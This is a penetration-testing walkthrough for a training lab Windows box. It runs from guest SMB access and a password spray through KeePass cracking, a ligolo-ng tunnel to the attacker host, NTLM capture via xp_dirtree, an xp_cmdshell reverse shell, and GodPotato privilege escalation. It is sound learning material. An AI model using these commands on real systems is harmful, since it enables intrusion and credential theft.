# New hire


*Lab link:*  https://www.hacksmarter.org/courses/f4018824-ce3a-42e0-afe7-33b041c1aafc/take

---
## Port scan
##### rustscan
```bash
rustscan -a 10.1.134.18 -g -- -Pn                                                                                                             
10.1.134.18 -> [135,139,445,3389,5985,49669]

```
##### nmap
```bash
PORT      STATE SERVICE       VERSION
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds?
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-12-11T22:44:11+00:00; -2s from scanner time.
| ssl-cert: Subject: commonName=WIN-0MTGMLVOBBO
| Not valid before: 2026-08-29T19:25:58
|_Not valid after:  2027-02-28T19:25:58
| rdp-ntlm-info: 
|   Target_Name: WIN-0MTGMLVOBBO
|   NetBIOS_Domain_Name: WIN-0MTGMLVOBBO
|   NetBIOS_Computer_Name: WIN-0MTGMLVOBBO
|   DNS_Domain_Name: WIN-0MTGMLVOBBO
|   DNS_Computer_Name: WIN-0MTGMLVOBBO
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-11T22:43:51+00:00
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
49669/tcp open  msrpc         Microsoft Windows RPC
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-12-11T22:43:52
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
|_clock-skew: mean: -2s, deviation: 0s, median: -2s

```

---
## Host resolution

since we have an open SMB port, we can get the host resolution using `netexec`
```bash
netexec smb 10.1.134.18 --generate-hosts-file host        
SMB         10.1.134.18     445    WIN-0MTGMLVOBBO  [*] Windowr 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTG) (signing:True) (SMBv1:None)
```

We can add the result to our attack machine `/etc/hosts` file.

---
## SMB enumeration

Using `netexec`, we can try to see if "anonymous" access is possible and and default Windows "guest" user is active.

"anonymous" access is blocked:
![[Pasted image 20261214164325.png]]

But, "guest" user is enable:
![[Pasted image 20261214164424.png]]

We can then enumerate users and shares.
![[Pasted image 20261214164729.png]]

Using `netexec`  with `spider_plus` module to enumerate shares content.
We also add the download flag so that we can download every files that the "guest" user can access. I wouldn't recommend this during a real engagement, but this is a standalone lab and for the sake of saving some time, it won't do any harm. 
```bash
netexec smb WIN-0MTGMLVOBBO -u 'guest' -p '' -M spider_plus -o SHARE=* DOWNLOAD_FLAG=True OUTPUT_FOLDER=.
```

And we success in getting 4 files from "HR".
![[Pasted image 20261214175119.png]]

![[Pasted image 20261214175137.png]]

---

## Exfiltrated files analysis

From the four found file on "HR" share, we conclude this:

1. Email username is composed of the first name and last name separated by a dot.
2. New user has a temporary password, the one we can find in the email file.

![[Pasted image 20261214172729.png]]

3. We have new hires full names. From this we can generate a list of a usernames.
![[Pasted image 20261214173137.png]]

4. In the recommendation letter, we see an other 2 possible users. both of them is added the the users list.
![[Pasted image 20261214175725.png]]

---
## Password spray

Using the created username list and the the temporary new users password, we can perform a password spray using `netexec`.

We can determine that 2 users are valid.
![[Pasted image 20261214181324.png]]

so first, enumerating shares with "tim.torner". We can see that he has read permission on "IT" share, but not "jose.castillo".
![[Pasted image 20261214181654.png]]

So lets get this files using `spider_plus` Module from `netexec`.
![[Pasted image 20261214182413.png]]

![[Pasted image 20261214182431.png]]

---
## Keepass DB password cracking

Only a locked "keepass" database file is interesting. 
I did try the previous compromised password but no success.
![[Pasted image 20261214184303.png]]

If the password is weak, we can try to crack it.

But first we need to convert the file to a hash using `keepass2john`.
![[Pasted image 20261214184502.png]]

And then, we need to crack the password using `john` or, in my case, `hashcat`.

![[Pasted image 20261214184636.png]]

![[Pasted image 20261214184657.png]]

And it is cracked!
![[Pasted image 20261214184723.png]]

We can now access the keepass DB.
![[Pasted image 20261214184827.png]]

"fred.green" credentials are valid and has the right permission on "IT" share
![[Pasted image 20261215202755.png]]

We can try to find out if any protocol gives us a valid session with `netexec` and since I'm a bit lazy, I created this script that uses `netexec` to try all possible protocols and determine which one to use with one command.

I'm sharing it on GitHub, feel free to give it a try: [https://github.com/ah9bf3/nxc_sweep/](https://github.com/ah9bf3/nxc_sweep/)

We can now see that "winrm" is the path to get a remote session.
![[Pasted image 20261215222339.png]]

![[Pasted image 20261215222735.png]]

---
## Machine enumeration

We detect an open MSSQL port that wasn't seen during ports enumeration.
```bash
netstat -ano
```
![[Pasted image 20261217214935.png]]

---
## Port forwarding

In order to be able to test this port correctly, we will need to forward it to our attack machine.
For this, I used `ligolo-ng`:

1. Setting up proxy interface
```bash
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
```
![[Pasted image 20261216204750.png]]
2. launching `ligolo-ng`
   ```bash
   sudo ./proxy -selfcert -laddr 0.0.0.0:11601 
   ```
   ![[Pasted image 20261216204737.png]]
3. sending Window proxy agent to target machine and launching it.
   ```powershell
   ./agent.exe -connect 10.200.139.237:11601 -ignore-cert
   ```
   ![[Pasted image 20261216204857.png]]

4. return to `logolo-ng` , selection the established session and set up the tunnel.
   ![[Pasted image 20261216205243.png]]![[Pasted image 20261216205253.png]]
   
5. Add the magic route to access all internal ports locally on Kali.
   ```bash
   sudo ip route add 240.0.0.1/32 dev ligolo  
   ```

6. finally, validate the the internal MSSQL is now accessible directly from our attack machine by scanning it.
   ![[Pasted image 20261216205631.png]]

---
## Abusing MSSQL

Using `netexec` We can verify that only "fred.green" is valid on the MSSQL service.
![[Pasted image 20261216205857.png]]

we can try to use `impacket-mssqlclint` to get a session and it worked!
```bash
impacket-mssqlclient WIN-0MTGMLVOBBO/fred.green:<pass>@240.0.0.1 -windows-auth 
```
![[Pasted image 20261216230142.png]]

Current user is not permitted to enable a shell. 
![[Pasted image 20261216230207.png]]

But we can find out with `enum_impersonate` that current user can impersonate on login "sa" account.

![[Pasted image 20261216230640.png]]

So let's execute `exec_as_login sa` to do so.

![[Pasted image 20261216230801.png]]

And we are using this new account.

we can try to steal NTLM hash by using `responder` and trying to access our ficsinal share using `xp_dirtree \\<attack_IP>\test`.

![[Pasted image 20261216231615.png]]

I got it.

```bash
sudo responder -I tun0
```
![[Pasted image 20261216231805.png]]

Unforgettably, it was not possible to crack it using "rockyou.txt" wordlist.
```bash
hashcat -a 0  sysadmin.hash  /usr/share/wordlists/rockyou.txt 
```
![[Pasted image 20261216231937.png]]

---
## Reverse shell 

Since NTLM hash was't crackable, we can get a reverse shell as "sysadmin" abusing "sa" account.

first, I'm launshing `penelope` for handling the listener and get a payload from it.
```bash
penelope -p 443 -i tun0  
```
![[Pasted image 20261216232430.png]]


Then, in `impacket-mssqlclient`  session, we execute `exec xp_cmdshell` with the generated payload.
![[Pasted image 20261216232618.png]]

 A reverse shell with "sysadmin" is established in `penelope`. 
![[Pasted image 20261216232943.png]]

---
## Privilege escalation

"sysadmin" have `SeImpersonatePrivilege`  privilege  which mean one thing -> IT'S POTATO TIME!
![[Pasted image 20261216233228.png]]
![[Pasted image 20261216233238.png]]

For this machine, will user  [GodPotato](https://github.com/BeichenDream/GodPotato/releases/download/V1.20/GodPotato-NET4.exe).

we can upload directly `GodPotato-Net4.exe` to victim:
1. `ctrl+d` to detach the reverse shell
2. upload exploit
    ![[Pasted image 20261216233749.png]]
3. reactivate reverse shell using `session`

Using GodPotato, I added "fred.green" to local administrator group.
```powershell
.\godp4.exe -cmd "cmd /c net localgroup Administrators fred.green /add"
```
![[Pasted image 20261216234147.png]]

And while we're at it, I also added him to RDP remote users group.
```powershell
.\godp4.exe -cmd "cmd /c net localgroup "Remote Desktop Users" fred.green /add"
```

We can then connect using RDP and getting an administrator shell.
![[Pasted image 20261216234426.png]]

the machine is compromised now!

---
## sysadmin password

We can find during local files enumeration "ssh.lnk" file. In it we can find "sysadmin" reused password for an SSH shortcut.

![[Pasted image 20261216234710.png]]

This step is possible without rooting the windows server machine since it is in "sysadmin" home directory.
![[Pasted image 20261216234825.png]]

---

Happy Hunting!